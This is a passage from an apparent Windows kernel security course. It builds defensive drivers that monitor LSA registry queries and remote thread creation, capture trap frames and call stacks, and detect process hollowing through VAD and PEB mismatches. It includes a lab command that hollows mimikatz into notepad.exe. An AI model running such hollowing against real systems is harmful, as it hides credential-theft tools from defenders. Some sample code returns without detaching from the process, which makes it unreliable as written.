					DbgPrint("[*] %wZ (PID %d) queried %wZ\n",
						imageFileName,
						PsGetProcessId(PsGetCurrentProcess()),
						regPath
					);
				}
			}
		}

		break;

	case RegNtPreQueryValueKey:

		queryValueInfo = (PREG_QUERY_VALUE_KEY_INFORMATION)Argument2;

		if (queryValueInfo == NULL || queryValueInfo->Object == NULL) {
			break;
		}

		status = CmCallbackGetKeyObjectIDEx(
			&cookie,
			queryValueInfo->Object,
			NULL,
			&regPath,
			0
		);

		if (!NT_SUCCESS(status) || regPath == NULL || regPath->Length == 0 || !MmIsAddressValid(regPath->Buffer)) {
			break;
		}	
		else {

			if (UnicodeStringContains((PUNICODE_STRING)regPath, L"\\Control\\Lsa")
				|| UnicodeStringContains((PUNICODE_STRING)regPath, L"LSASS.exe")) {
				if (SeLocateProcessImageName(PsGetCurrentProcess(), &imageFileName) == STATUS_SUCCESS) {
					DbgPrint("[*] %wZ (PID %d) queried %wZ\n", 
						imageFileName, 
						PsGetProcessId(PsGetCurrentProcess()),	
						regPath
					);
				}
			}
		}

	default:
		break;
	}

	return STATUS_SUCCESS;
}
```

The `Altitude` refers to the priority or ordering level assigned to a callback when it is registered. Altitudes determine the `sequence in which multiple callbacks for the same event type are invoked` by the system. Higher altitude values are processed later, `giving lower altitude callbacks the opportunity to act first`.


```cpp
VOID DriverUnload(PDRIVER_OBJECT DriverObject) {

	UNREFERENCED_PARAMETER(DriverObject);
	CmUnRegisterCallback(cookie);
	DbgPrint("[*] Driver unloaded...\n");
}

extern "C" NTSTATUS DriverEntry(PDRIVER_OBJECT DriverObject, PUNICODE_STRING RegistryPath) {

	UNREFERENCED_PARAMETER(RegistryPath);
	UNREFERENCED_PARAMETER(DriverObject);

	NTSTATUS status;
	UNICODE_STRING altitude = RTL_CONSTANT_STRING(L"370002");

	status = CmRegisterCallbackEx(callbackRoutine, &altitude, DriverObject, NULL, &cookie, NULL);

	if (!NT_SUCCESS(status)) {
		DbgPrint("[X] CmRegisterCallback failed...\n");
		return status;
	}

	DriverObject->DriverUnload = DriverUnload;
	DbgPrint("[*] Driver sucessfully loaded...\n");
	return STATUS_SUCCESS;
}
```

Once the driver has been deployed to the test machine, all `pre-query` and `post-creation` operations on registry paths containing the strings `\\Control\\Lsa` or `Lsass.exe` are displayed, as well as the PID of the process that initiated the operation, in addition to its path:

```powershell
C:\> Get-Item -Path Registry::HKEY_LOCAL_MACHINE\SYSTEM\ControlSet001\Control\Lsa
```

![PowerShell window displaying a registry query for HKEY_LOCAL_MACHINE\SYSTEM\ControlSet001\Control\Lsa. Below, WinDbg shows a command window with kd output, listing powershell.exe querying the registry path multiple times.](images/module-303-042.png)

<div class="card bg-light">
    <div class="card-body">
        <p class="mb-0">
            Monitoring Windows Registry keys aligns with MITRE D3FEND's 
            <a href="https://d3fend.mitre.org/technique/d3f%3AFileIntegrityMonitoring/">File Integrity Monitoring (D3-FIM)</a> 
            and 
            <a href="https://d3fend.mitre.org/technique/d3f%3ASystemDaemonMonitoring/">System Daemon Monitoring (D3-SDM)</a> 
            techniques. D3-FIM detects unauthorized changes to registry keys by comparing their current state to a known baseline, while D3-SDM involves tracking modifications to system-level processes and configurations, including registry-based data.
        </p>
    </div>
</div>

Once we are done with testing, we unload the driver using `undeploy.ps1`.

```powershell
PS C:\Kernel-Telemetry-Test> undeploy.ps1 RegistryNotify
```

---

#### Registry Operations Notification Callback Internals

The internal kernel function responsible for calling notification callbacks on registry operations is `CmpCallCallBacksEx`:

```cpp
__int64 __fastcall CmpCallCallBacksEx(unsigned int a1, __int64 a2, __int64 a3, char a4, unsigned int a5, __int64 a6, _QWORD *a7)
{

  <SNIP>
	
      if ( !a3 || (*((_DWORD *)v13 + 5) & 1) == 0 )
        v21 = a2;
      v22 = ((__int64 (__fastcall *)(__int64, _QWORD, __int64))v13[5])(v13[4], (int)a1, v21);
  
  <SNIP>
  
      CmpCallbackFillObjectContext(v27, v25, v30 + 24);
      if ( v8 && (*(_DWORD *)(v30 + 20) & 1) != 0 )
        v31 = (__int64)v47;
      else
        v31 = (__int64)v25;
      v43 = (*(__int64 (__fastcall **)(_QWORD, _QWORD, __int64))(v30 + 40))(*(_QWORD *)(v30 + 32), (int)a5, v31);
    
  return (unsigned int)v23;

}
```

By examining the cross-references to this function on IDA (by pressing "`x`" on the function's name), we can see all the routines that trigger the registry operation notification callback. This includes all kernel-level routines that interact with the Windows registry, such as `NtQueryValueKey`, `NtSetInformationKey`, `NtQueryValueKey`, and so on:

![IDA Pro interface showing cross-references to CmpCallCallBacksEx. Lists functions like NtQueryValueKey, CmPostCallbackNotification, and others with addresses. Pseudocode window displays the function definition for CmpCallCallBacksEx.](images/module-303-043.png)


# Thread Creation Callback & Context Retrieval
## Thread Creation Notification Callback

We'll now look at a key type of notification: `thread creation and termination callbacks`. These callbacks are essential for confirming that a process has begun execution, allowing us to analyze it post-creation. This is particularly useful for detecting techniques like [`Process Hollowing`](https://attack.mitre.org/techniques/T1055/012/), which modify a process after it is created and often evade process creation-based detection methods. 

Threads also carry valuable data that can help differentiate between legitimate execution and suspicious behavior, such as threads spawned by implants or code injection.

<div class="card bg-light">
    <div class="card-body">
				 <p class="mb-0">Let's navigate to the bottom of this section and click on "<code>Click here to spawn the target system!</code>". 
				   Then, let's RDP into the Target IP using the provided credentials. 
				   The vast majority of the actions/commands covered from this point up to end of this section can be replicated inside the target, offering a more comprehensive grasp of the topics presented. </p>
    </div>
</div>

<div class="card bg-light">
    <div class="card-body">
	  <p class="mb-0">The <code>ThreadsMonitor</code> Visual Studio project (<code>C:\Kernel-Telemetry-Dev\Kernel-Telemetry-Drivers\ThreadsMonitor.sln</code>) contains all the code demonstrated here.</p>
    </div>
</div>

There is only `one` valid callback function prototype for thread-related creation/termination notifications, and it must be of type [PCREATE_THREAD_NOTIFY_ROUTINE](https://learn.microsoft.com/en-us/windows-hardware/drivers/ddi/ntddk/nc-ntddk-pcreate_thread_notify_routine):

```cpp
PCREATE_THREAD_NOTIFY_ROUTINE PcreateThreadNotifyRoutine;

void PcreateThreadNotifyRoutine(
  [in] HANDLE ProcessId,
  [in] HANDLE ThreadId,
  [in] BOOLEAN Create
)
```

The callback function is straightforward and takes three parameters: `ProcessId`, which is the PID of the process owning the thread; `ThreadId`, the ID of the thread itself; and `Create`, a boolean indicating whether the thread is being created (`TRUE`) or terminated (`FALSE`).

<div class="card bg-light">
    <div class="card-body">
        <p class="mb-0">
            Monitoring thread creation aligns with MITRE D3FEND's 
            <a href="https://d3fend.mitre.org/technique/d3f%3ASystemCallAnalysis/">System Call Analysis (D3-SCA)</a> 
            and 
            <a href="https://d3fend.mitre.org/technique/d3f%3AProcessAnalysis/">Process Analysis (D3-PA)</a> 
            techniques. D3-SCA involves analyzing system calls like <a href="https://learn.microsoft.com/en-us/windows/win32/api/processthreadsapi/nf-processthreadsapi-createthread"><code>CreateThread</code></a> to detect unauthorized behavior, while D3-PA focuses on observing running processes to identify conditions indicative of adversary activity.
        </p>
    </div>
</div>

---

## Remote Thread Creation

To illustrate how a thread creation callback can be used (i.e. remote thread creation), we'll design a driver that detects when a process creates a thread in another process - a behavior typical of techniques like [CreateRemoteThread](https://learn.microsoft.com/en-us/windows/win32/api/processthreadsapi/nf-processthreadsapi-createremotethread) or [NtCreateThreadEx](https://ntdoc.m417z.com/ntcreatethreadex), often used in `code injection scenarios`.

The callback compares the PID of the process that created the thread, obtained via [`PsGetCurrentProcessId`](https://learn.microsoft.com/en-us/windows-hardware/drivers/ddi/ntddk/nf-ntddk-psgetcurrentprocessid), with the target process's PID provided by `ProcessId`. If the two values differ, it indicates that the thread is being created in a `remote process`, which is an indicator of potential remote code injection activity.

```cpp
VOID ThreadNotifyRoutine(
    HANDLE ProcessId,
    HANDLE ThreadId,
    BOOLEAN Create
)
{
    if (Create) {
        if (PsGetCurrentProcessId() != ProcessId) {

            PEPROCESS callingProcess = IoGetCurrentProcess();
            PEPROCESS remoteProcess;

            NTSTATUS status = PsLookupProcessByProcessId(ProcessId, &remoteProcess);
            if (NT_SUCCESS(status)) {
                DbgPrint("[!] Remote thread creation detected\n"
                    "\tOrigin PID: %lu\n"
                    "\tThread ID : %lu\n"
                    "\tTarget PID : %lu\n",
                    (ULONG_PTR)PsGetProcessId(callingProcess),
                    (ULONG_PTR)ThreadId,
                    (ULONG_PTR)PsGetProcessId(remoteProcess)
                );
            }
        }
    }
}
```

The callback function will be set and removed using the [``PsSetCreateThreadNotifyRoutine``](https://learn.microsoft.com/en-us/windows-hardware/drivers/ddi/ntddk/nf-ntddk-pssetcreatethreadnotifyroutine) and [``PsRemoveCreateThreadNotifyRoutine``](https://learn.microsoft.com/en-us/windows-hardware/drivers/ddi/ntddk/nf-ntddk-psremovecreatethreadnotifyroutine) functions.

```cpp
extern "C" VOID DriverUnload(
	PDRIVER_OBJECT DriverObject
)
{
	UNREFERENCED_PARAMETER(DriverObject);

	NTSTATUS status = PsRemoveCreateThreadNotifyRoutine(ThreadNotifyRoutine);
	
   if (!NT_SUCCESS(status)) {
		DbgPrint("[-] PsRemoveCreateThreadNotifyRoutine failed: %x\n", status);
		return;
	}

	DbgPrint("[+] Thread notification routine removed...\n");
}

extern "C" NTSTATUS DriverEntry(
	PDRIVER_OBJECT DriverObject,
	PUNICODE_STRING RegistryPath
)
{
	UNREFERENCED_PARAMETER(RegistryPath);

	NTSTATUS status = PsSetCreateThreadNotifyRoutine(ThreadNotifyRoutine);
	
  if (!NT_SUCCESS(status)) {
		DbgPrint("[-] PsSetCreateThreadNotifyRoutine failed: %x\n", status);
		return status;
	}

	DbgPrint("[+] Thread notification routine set...\n");

	DriverObject->DriverUnload = DriverUnload;
	return STATUS_SUCCESS;
}
```

On the WinDbg output side, we will be notified to all thread creations occurring in remote processes. In this case, the `System.exe` process creates threads in remote processes, which is considered `legitimate` given its nature.

```shell
[!] Remote thread creation detected
	Origin PID: 4
	Thread ID : 4544
	Target PID : 4232
[!] Remote thread creation detected
	Origin PID: 4
	Thread ID : 3248
	Target PID : 6580
[!] Remote thread creation detected 
	Origin PID: 4
	Thread ID : 4212
	Target PID : 1628
```

---

## Gathering Thread Context

In upcoming scenarios, we will need deeper insight into a thread’s internal state, specifically its user-mode context, including the [register values](https://learn.microsoft.com/en-us/windows/win32/api/winnt/ns-winnt-context) and stack contents, at a specific moment of the thread's execution. To do this, we can retrieve the thread's `TrapFrame`, which is a snapshot of the thread's CPU registers taken when its execution transitions from user mode to kernel mode. Once the kernel completes its operations, it uses the saved `TrapFrame` to restore the thread's user-mode state, ensuring a smooth continuation of the thread's tasks.

<!--
<div class="card bg-light">
    <div class="card-body">
	  <p class="mb-0">More precisely, a <code>TrapFrame</code> is saved when the <code><a href="https://techcommunity.microsoft.com/blog/askperf/what-is-irql-and-why-is-it-important/372666">IRQL (Interrupt Request Level)</a></code> changes.</p>
    </div>
</div>
-->

A thread's `TrapFrame` is contained in the `TrapFrame` member of its `KTHREAD` structure; it is of type [`KTRAP_FRAME`](https://www.vergiliusproject.com/kernels/x64/windows-10/22h2/_KTRAP_FRAME). 

```shell
0: kd> dt _KTHREAD TrapFrame
   
   +0x090 TrapFrame        : Ptr64 _KTRAP_FRAME
```

<div class="card bg-light">
    <div class="card-body">
	  <p class="mb-0">The <code>KTHREAD</code> structure (also known as the Thread Control Block) is included within the <code><a href="https://www.vergiliusproject.com/kernels/x64/windows-10/22h2/_ETHREAD">ETHREAD</a></code> structure of a kernel thread object, with <code>KTHREAD</code> located at offset <code>0x0</code> of <code>ETHREAD</code>.</p>
    </div>
</div>


This [structure](https://www.vergiliusproject.com/kernels/x64/windows-10/22h2/_KTRAP_FRAME) contains all the key elements of the thread’s context, including general-purpose registers like `RAX`, `RCX`, and `RDX`, [segment registers](https://0xinfection.github.io/reversing/pages/part-11-segment-registers.html) base such as `GsBase`, and control registers such as `RIP` for the instruction pointer and `RSP` for the stack pointer. In some situations, such as when a [hardware breakpoint](https://cymulate.com/blog/blindside-a-new-technique-for-edr-evasion-with-hardware-breakpoints/) is active, [debug registers](https://en.wikipedia.org/wiki/X86_debug_register) (`DR0` to `DR7`) are also saved.

```shell
1: kd> dt _KTRAP_FRAME
ntdll!_KTRAP_FRAME
	<SNIP>
	
   +0x030 Rax              : Uint8B
   +0x038 Rcx              : Uint8B
   +0x040 Rdx              : Uint8B
   +0x048 R8               : Uint8B
   +0x050 R9               : Uint8B
   +0x058 R10              : Uint8B
   +0x060 R11              : Uint8B
   +0x068 GsBase           : Uint8B
   
	<SNIP>
```

Since `KTHREAD` is embedded at the start of the `ETHREAD` structure, the trap frame can be accessed by applying an offset from the base of the `ETHREAD` object. This offset, defined as `TRAPFRAME_OFFSET`, is specified in the `utils.h` header file.

It is important to note that the `KTRAP_FRAME` structure is not directly embedded within `KTHREAD` as the `TrapFrame` member is a `pointer`. Thus, we must retrieve the value stored at that pointer to access the actual trap frame. In our implementation, we choose to display the PID, TID, and a selection of register values at the time of thread creation:

```cpp
VOID ThreadNotifyRoutine(
	HANDLE ProcessId,
	HANDLE ThreadId,
	BOOLEAN Create
)
{
	if (Create) {
		KTRAP_FRAME* TrapFrame = *(KTRAP_FRAME**)(((PUCHAR)PsGetCurrentThread() + TRAPFRAME_OFFSET));

		if (TrapFrame) {

			DbgPrint("\n[+] PID : %d\n"
				"[+] TID : %d\n"
				"[+] Trapframe:\n"
				"\tRip: %p\tRsp: %p\tRbp: %p\tRax: %p\n"
				"\tRbx: %p\tRcx: %p\tRdx: %p\tRsi: %p\n"
				"\tRdi: %p\tR8:  %p\tR9:  %p\tR10: %p\n"
				"\tR11: %p\n",
				ProcessId,
				ThreadId,
				TrapFrame->Rip, TrapFrame->Rsp, TrapFrame->Rbp, TrapFrame->Rax,
				TrapFrame->Rbx, TrapFrame->Rcx, TrapFrame->Rdx, TrapFrame->Rsi,
				TrapFrame->Rdi, TrapFrame->R8, TrapFrame->R9, TrapFrame->R10,
				TrapFrame->R11);
		} else {
			DbgPrint("[+] No Trapframe\n");
		}	
	}
}
```

<div class="card bg-light mt-2">
    <div class="card-body">
        <p class="mb-0">
		  <code>TrapFrames</code> will be useful later in this module, as this structure also allows us to access the parameters of the system calls we intend to intercept.
        </p>
    </div>
</div>


Once the callback has been set up with `PsSetCreateThreadNotifyRoutine` and the driver deployed, we obtain the set of required registers contained in the `TrapFrame` of each newly created thread:

![Debugger output showing thread notification routine set. Displays details for processes with PIDs 7732 and 1288, including TIDs 9156, 4344, and 4384. Each entry includes a trapframe with register values like Rip, Rsp, Rbp, Rax, and others.](images/module-303-045.png)

In addition to the analytical capabilities provided by the `TrapFrame` such as inspecting system call parameters at specific events, analyzing stack data, or monitoring debug registers, it also `gives us the ability to modify the value of a register if needed`.

#### User-mode & Kernel-mode Thread Call Stacks

Another key element specific to threads that we'll rely on later is the `thread's call stack`. It provides valuable insight into the execution context during an event. Each thread has two stacks: a `user stack` and a `kernel stack`. When execution switches to kernel mode, the kernel stack tracks the sequence of calls and their parameters through the kernel functions, just like the user stack does in user mode for user-mode functions.

In fact, the `k` command in WinDbg allows us to view both stacks when debugging the kernel. Kernel call stack frames can be identified by return addresses prefixed with `0xFFFF`, unlike user-mode return addresses which are prefixed with `0x7FF`. Return addresses are shown in the "`RetAddr`" column of the of the command output.

![Debugger output showing a call stack with kernel and user stack sections. Kernel stack includes functions like nt!MmCopyVirtualMemory and nt!KiSystemServiceCopyEnd. User stack includes functions like lsasrv!LsapCopyFromClient and RPCRT4!Invoke. Each entry lists child stack pointer, return address, and call site.](images/module-303-044.png)

The `RtlWalkFrameChain` function enables us to capture each of these call stacks from the kernel by specifying `RTL_WALK_USER_MODE_STACK` or `RTL_WALK_KERNEL_MODE_STACK` to define the type of stack we wish to capture. The following example shows how to capture and superimpose the two stacks:

<div class="card bg-light mt-2">
    <div class="card-body">
        <p class="mb-0">
            The constants <code>RTL_WALK_USER_MODE_STACK</code> and <code>RTL_WALK_KERNEL_MODE_STACK</code> are defined in the kernel version of the <code>utils.h</code> header file.
        </p>
    </div>
</div>

```cpp
VOID ThreadNotifyRoutine(
	HANDLE ProcessId,
	HANDLE ThreadId,
	BOOLEAN Create
)
{

	UNREFERENCED_PARAMETER(ProcessId);
	UNREFERENCED_PARAMETER(ThreadId);

	if (Create) {
	
		PVOID userStackFrames[MAX_STACK_FRAMES];
		ULONG userFramesCaptured = RtlWalkFrameChain(userStackFrames, MAX_STACK_FRAMES, RTL_WALK_USER_MODE_STACK);

		PVOID kernelStackFrames[MAX_STACK_FRAMES];
		ULONG kernelFramesCaptured = RtlWalkFrameChain(kernelStackFrames, MAX_STACK_FRAMES, RTL_WALK_KERNEL_MODE_STACK);

		ULONG i = 0;

		for (i = 0; i < userFramesCaptured; i++) {
			DbgPrint("[*] Frame %d: 0x%p\n", i, userStackFrames[i]);
		}

		for (ULONG j = 0; j < kernelFramesCaptured; j++) {
			DbgPrint("[*] Frame %d: 0x%p\n", i+j, kernelStackFrames[j]);
		}

		DbgPrint("\n");
	}
}
```

Once the driver is deployed, we obtain the `complete (user + kernel) call stack` for each newly created thread:

```shell
[*] Frame 0: 0xFFFFF80381211063
[*] Frame 1: 0xFFFFF803616551A6
[*] Frame 2: 0xFFFFF8036167C40A
[*] Frame 3: 0xFFFFF8036167BBF0
[*] Frame 4: 0xFFFFF8036167B746
[*] Frame 5: 0xFFFFF80361412505
[*] Frame 6: 0xFFFFF80361403370
[*] Frame 7: 0xFFFFF8036167091A
[*] Frame 8: 0xFFFFF803612E6144
[*] Frame 9: 0xFFFFF803612157B1
[*] Frame 10: 0xFFFFF803613B6409
[*] Frame 11: 0xFFFFF8036135A025
[*] Frame 12: 0xFFFFF80361407588

[*] Frame 0: 0x00007FFC2D770304
[*] Frame 1: 0x00007FFC2D6E2BD9
[*] Frame 2: 0x00007FFC2D6E2A66
[*] Frame 3: 0x00007FFC2D6E41B1
[*] Frame 4: 0x00007FFC2D6E1CB9
[*] Frame 5: 0x00007FFC2D71D566
[*] Frame 6: 0x00007FFC2B837374
[*] Frame 7: 0x00007FFC2D71CC91
[*] Frame 8: 0xFFFFF80381211063
[*] Frame 9: 0xFFFFF803616551A6
[*] Frame 10: 0xFFFFF8036167C40A
[*] Frame 11: 0xFFFFF8036167BBF0
[*] Frame 12: 0xFFFFF8036167B746
[*] Frame 13: 0xFFFFF80361412505
[*] Frame 14: 0xFFFFF80361403370
[*] Frame 15: 0xFFFFF8036167091A
[*] Frame 16: 0xFFFFF803612E6144
[*] Frame 17: 0xFFFFF803612157B1
[*] Frame 18: 0xFFFFF8036121549B
[*] Frame 19: 0xFFFFF80361412505
```

Capturing the call stack will later prove useful for detecting the execution of certain types of implants.

<div class="card bg-light">
    <div class="card-body">
        <p class="mb-0">
            Monitoring thread creation can help detect adversary techniques such as 
            <a href="https://attack.mitre.org/techniques/T1055/003/">Thread Execution Hijacking (T1055.003)</a> 
            and 
            <a href="https://attack.mitre.org/techniques/T1055/005/">Thread Local Storage Injection (T1055.005)</a> 
            within the MITRE ATT&CK framework.
        </p>
    </div>
</div>

Once we are done with testing, we unload the driver using `undeploy.ps1`.

```powershell
PS C:\Kernel-Telemetry-Test> undeploy.ps1 ThreadsMonitor
```

#### Thread Creation Notification Callback Internals

This type of callback is triggered during the `initialization` and `termination` of a thread within a process, with these operations being managed by the kernel-mode internal functions `PspInsertThread` and `PspExitThread`, respectively. The `PspCallThreadNotifyRoutines` function is invoked within both of these routines and is responsible for notifying all drivers that have registered callbacks for this type of event.

```cpp
__int64 __fastcall PspInsertThread(__int64 a1, __int64 a2, __int64 a3, _DWORD *a4, int a5, _BYTE *a6, __int64 a7, __int64 a8, __int64 a9, _QWORD *a10, _OWORD *a11)
{
  
  <SNIP>
	
  if ( (*(_DWORD *)(v12 + 2172) & 1) == 0 || *(_QWORD *)(v12 + 2240) )
  {
    LOBYTE(v30) = 1;
    PspCallThreadNotifyRoutines(a1, v30, 0LL);
  }

  <SNIP>
}
```

```cpp
__int64 __fastcall PspExitThread(unsigned int a1)
{
  
  <SNIP> 
	
  if ( (*(_DWORD *)(v3 + 2172) & 1) == 0 || *(_QWORD *)(v3 + 2240) )
    PspCallThreadNotifyRoutines(CurrentThread, 0, 0);

  <SNIP>
  
}
```

`PspCallThreadNotifyRoutines` iterates over the callbacks stored in the `PspCreateThreadNotifyRoutine` array and invokes them one by one:

```cpp
__int64 __fastcall PspCallThreadNotifyRoutines(_QWORD *a1, unsigned __int8 a2, char a3)
{
  
  <SNIP>
  
 if ( (PspNotifyEnableMask & 0x10) != 0 )
      {
        v11 = &PspCreateThreadNotifyRoutine;   // Kernel array containing all pointers to callback functions
        v12 = 64;
        do
        {
          result = ExReferenceCallBackBlock(v11, a2);
          v13 = result;
          if ( result )
          {
            if ( (*(_DWORD *)(result + 16) & 1) != 0 )
              (*(void (__fastcall **)(_QWORD, _QWORD, _QWORD))(result + 8))(*(_QWORD *)(a1[68] + 1088LL), a1[144], v3);
            result = ExDereferenceCallBackBlock(v11, v13);
          }
          ++v11;
          --v12;
        }
        while ( v12 );
      }
  
  <SNIP>
}

```


# Detect Process Hollowing/Tampering

The second image tampering technique we aim to detect with a defensive driver is [Process Hollowing](https://attack.mitre.org/techniques/T1055/012/). This technique, widely used by malware and a precursor to more recent methods like `Process Ghosting`, works by creating a legitimate process in a suspended state. The original memory of this process is then overwritten with a malicious PE image. The loader takes care of performing relocations and fixing the import table before resuming the process, redirecting execution to the new entry point.

<div class="card bg-light">
    <div class="card-body">
        <p class="mb-0">
            Process Hollowing is categorized by the MITRE ATT&CK framework as technique 
            <a href="https://attack.mitre.org/techniques/T1055/012/">T1055.012</a> under the Process Injection (T1055) technique. 
            Process Doppelgänging, a similar method that leverages Windows Transactional NTFS (TxF) to avoid detection, is categorized as 
            <a href="https://attack.mitre.org/techniques/T1055/013/">T1055.013</a> under the same Process Injection technique.
        </p>
    </div>
</div>


<div class="card bg-light">
    <div class="card-body">
				 <p class="mb-0">Let's navigate to the bottom of this section and click on "<code>Click here to spawn the target system!</code>". 
				   Then, let's RDP into the Target IP using the provided credentials. 
				   The vast majority of the actions/commands covered from this point up to end of this section can be replicated inside the target, offering a more comprehensive grasp of the topics presented. </p>
    </div>
</div>

<u>Within the test VM, we can locate the compiled sample program, and tools at the following paths:</u>

- **Start-Hollow.ps1**: `C:\Kernel-Telemetry-Test\Artifacts\Start-Hollow.ps1`
- **Mimikatz.exe**: `C:\Kernel-Telemetry-Test\Artifacts\mimikatz.exe`
- **SharpGhost.exe**: `C:\Kernel-Telemetry-Test\Artifacts\SharpGhost.exe`

---

To demonstrate this technique, we'll use the [Start-Hollow.ps1](https://github.com/FuzzySecurity/PowerShell-Suite/blob/master/Start-Hollow.ps1) script from the [PowerShell-Suite](https://github.com/FuzzySecurity/PowerShell-Suite/tree/master) project (`C:\Kernel-Telemetry-Test\Artifacts\Start-Hollow.ps1`).

On the test machine, we first import the `Start-Hollow` function from the `Start-Hollow.ps1` PowerShell script as follows:

```powershell
PS C:\Kernel-Telemetry-Test\Artifacts> . .\Start-Hollow.ps1
```

In this example, we perform process hollowing by injecting the `mimikatz.exe` image into a suspended `notepad.exe` process using the following command:

```powershell
PS C:\Kernel-Telemetry-Test\Artifacts> Start-Hollow -sponsor C:\Windows\System32\notepad.exe -Hollow C:\Kernel-Telemetry-Test\Artifacts\mimikatz.exe -Verbose
```

Once the command is executed, the hollowed process successfully spawns as `mimikatz.exe` instead of `notepad.exe`:

![PowerShell window running Start-Hollow with notepad.exe as sponsor and mimikatz.exe as hollow. Verbose output shows steps like opening file, creating sections, duplicating sections to sponsor, and creating hollow main thread. Another window displays mimikatz version 2.2.0 with author information.](images/module-303-049.png)

If we inspect the process details in `System Informer`, everything appears legitimate, `and nothing raises suspicion` (except for the fact that the Notepad GUI doesn't show up, though we could easily choose a process without a GUI to avoid this anomaly).

![Properties window for notepad.exe showing file details. Version 10.0.19041.1865. Image file name is C:\Windows\System32\notepad.exe. Command line and current directory are also C:\Windows\System32. Tabs include General, Statistics, Performance, and more.](images/module-303-048.png)

Now let's examine the memory space of the process. We observe a 4 KB read-only region starting at the base address `0x40000000`.

![Memory properties for notepad.exe showing base addresses, types, sizes, and protections. Highlighted entry: base address 0x40000000, type "Private: Commit," size 4 kB, protection "R." Tabs include General, Statistics, Performance, and more.](images/module-303-047.png)

Additionally, we inspect the contents of this memory region and identify a `PE-formatted file`. This is the `mimikatz.exe` image, to which the execution has been redirected.

![Memory properties for notepad.exe with a hex dump window open. Shows base addresses, types, sizes, and protections. Hex dump displays data for address range 0x40000000 - 0x40001000, starting with "MZ" header. Tabs include General, Statistics, Performance, and more.](images/module-303-046.png)

Looking at the process's PEB, we see that the `ImageBaseAddress` of `notepad.exe` matches the base address of the suspicious memory region. This address is also used as the base for the first module listed in the process's loaded modules, which is `notepad.exe`, indicating it was initialized by the PE loader as the main module:

```shell
0: kd> !peb

PEB at 000000f041b0b000
    InheritedAddressSpace:    No
    ReadImageFileExecOptions: No
    BeingDebugged:            No
    ImageBaseAddress:         0000000040000000
    NtGlobalFlag:             0
    NtGlobalFlag2:            0
    Ldr                       00007ffe8843c4c0
    Ldr.Initialized:          Yes
    Ldr.InInitializationOrderModuleList: 000002a69dd81870 . 000002a69dd904a0
    Ldr.InLoadOrderModuleList:           000002a69dd819e0 . 000002a69dd90480
    Ldr.InMemoryOrderModuleList:         000002a69dd819f0 . 000002a69dd90490
            Base TimeStamp                     Module
        40000000 5e5a3963 Feb 29 11:13:55 2020 C:\Windows\System32\notepad.exe
	<SNIP>
```

Now, let's inspect the VAD tree of the hollowed process `notepad.exe`:

```shell
2: kd> !vad

VAD             Level         Start             End              Commit
ffffd30d2f1f57d0  4           40000           40132             307 Private      READWRITE            
<SNIP>
ffffd30d32c64c60  3       7ff651ec0       7ff651ef7               4 Mapped  Exe  EXECUTE_WRITECOPY  \Windows\System32\notepad.exe
```

When inspecting the VAD of the hollowed process, we see that the starting address associated with the original `notepad.exe` is actually `7ff651ec0`, which differs from the one claimed by the PEB. Additionally, the address `0x40000000` doesn't map to any known image. This `mismatch` between the `VAD` and the `LDR` data in the `PEB` clearly indicates an inconsistency, and that's the IOC we'll be looking for.

---

## Crafting a Defensive Kernel Driver for Process Hollowing Detection

To detect process hollowing, our driver will check for inconsistencies between the process's VAD and its PEB's LDR for each newly created thread. A thread notification callback is used as it triggers `after hollowing occurs`, unlike a process creation callback, which `triggers before`.

We'll define a function named `inspectPeb` that takes a pointer to an `EPROCESS` structure and the Virtual Page Number (VPN) of the address to check for. This routine `compares the VAD entry` for the address with the corresponding LDR information in the PEB to verify that the process’s base image address is consistent across both structures.

The routine first obtains a pointer to the undocumented `PsGetProcessPeb` via [MmGetSystemRoutineAddress](https://learn.microsoft.com/en-us/windows-hardware/drivers/ddi/wdm/nf-wdm-mmgetsystemroutineaddress), enabling access to the target process’s PEB. This demonstrates that symbol-based function resolution, similar to [GetProcAddress](https://learn.microsoft.com/en-us/windows/win32/api/libloaderapi/nf-libloaderapi-getprocaddress) in user mode, is achievable in kernel mode. The driver then attaches to the target process using [KeStackAttachProcess](https://learn.microsoft.com/en-us/windows-hardware/drivers/ddi/ntifs/nf-ntifs-kestackattachprocess) to safely interact with its memory space.

Next, we retrieve the address of the `LDR` field at offset `0x18` within the PEB and store it in `LdrAddress`. We then retrieve the head of the list. Since the `first LDR entry always corresponds to the main module`, we will focus on that one. Finally, we `compare the starting VPN` from the VAD with the `VPN of the LDR's main module` to check for consistency. If there is any difference between the two VPNs, `inpectPeb` will return `TRUE` to indicate an effectivue inconsistency and a possible Process Hollowing. Otherwise, it return `FALSE`, meaning there is no irregularity.

<div class="card bg-light">
    <div class="card-body">
	  <p class="mb-0">The <code>HollowMonitor</code> Visual Studio project (<code>C:\Kernel-Telemetry-Dev\Kernel-Telemetry-Drivers\HollowMonitor.sln</code>) contains all the code demonstrated here.</p>
    </div>
</div>

```cpp
#include "utils.h"

BOOLEAN inpectPeb(PEPROCESS Process, ULONG64 VpnStart) {

	PSGETPROCESSPEB PsGetProcessPeb;  
	UNICODE_STRING FunctionName;
	KAPC_STATE ApcState;
	NTSTATUS Status;

	PVOID PebAddress = NULL;
	PVOID LdrAddress = NULL;

	RtlInitUnicodeString(&FunctionName, L"PsGetProcessPeb");
	PsGetProcessPeb = (PSGETPROCESSPEB)MmGetSystemRoutineAddress(&FunctionName);
	if (!PsGetProcessPeb) {
		DbgPrint("Failed to get PsGetProcessPeb address\n");
		return FALSE;
	}

	KeStackAttachProcess(Process, &ApcState);

	__try {
		PebAddress = PsGetProcessPeb(Process);
	}
	__except (EXCEPTION_EXECUTE_HANDLER) {
		Status = GetExceptionCode();
		return FALSE;
	}

	__try {
		RtlCopyMemory(&LdrAddress, (PVOID)((PUCHAR)PebAddress + 0x018), sizeof(PVOID));
	}
	__except (EXCEPTION_EXECUTE_HANDLER) {
		Status = GetExceptionCode();
		DbgPrint("Exception occurred while reading Ldr: %08x\n", Status);
		return FALSE;
	}

	PPEB_LDR_DATA Ldr = (PPEB_LDR_DATA)LdrAddress;
	if (!MmIsAddressValid(Ldr))
	{
		KeUnstackDetachProcess(&ApcState);
		return FALSE;
	}

	LIST_ENTRY* head = &Ldr->InMemoryOrderModuleList;
	LIST_ENTRY* current = head->Flink;

	PLDR_DATA_TABLE_ENTRY entry = CONTAINING_RECORD(current, LDR_DATA_TABLE_ENTRY, InMemoryOrderLinks);

	if (VpnStart != GetUserModeAddressVpn((ULONG64)entry->DllBase)) {
		return TRUE;
	}

	KeUnstackDetachProcess(&ApcState);
	return FALSE;
}
```

